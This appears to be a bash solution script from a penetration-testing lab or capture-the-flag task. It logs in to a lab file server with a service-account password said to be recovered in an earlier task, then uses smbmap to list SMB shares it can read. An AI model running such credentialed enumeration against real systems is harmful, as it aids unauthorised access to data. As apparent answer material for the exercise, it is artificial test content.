#!/bin/bash

TARGET="files.carmichael.lab"
USER="svc_backup"
PASS='W1nter2023!'

# Authenticate with the credential recovered in Task 9 and re-enumerate
# shares that the anonymous session of Task 3 could not read
RESULT=$(smbmap -H "${TARGET}" -u "${USER}" -p "${PASS}" 2>/dev/null \
    | awk '/READ ONLY|READ, WRITE/ {print $1}' \
    | grep -ivE '^(public|backups|IPC\$|ADMIN\$|C\$)$' \
    | head -n1)

if [[ -n "${RESULT}" ]]; then
    echo "${RESULT}: READ granted as ${USER}"
fi
